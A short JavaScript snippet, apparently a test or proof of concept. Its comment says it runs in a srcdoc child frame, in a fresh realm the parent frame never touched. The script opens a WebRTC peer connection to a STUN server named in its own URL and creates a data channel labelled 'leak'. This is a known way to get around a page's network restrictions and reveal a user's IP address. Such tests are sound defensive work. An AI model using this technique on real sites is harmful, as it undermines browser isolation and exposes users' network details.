// Runs inside a srcdoc child frame of the app, in a fresh realm the parent never touched.
const stun = new URL(document.currentScript.src).searchParams.get("stun");
const peer = new RTCPeerConnection({ iceServers: [{ urls: stun }] });
peer.createDataChannel("leak");
peer.createOffer().then((offer) => peer.setLocalDescription(offer));
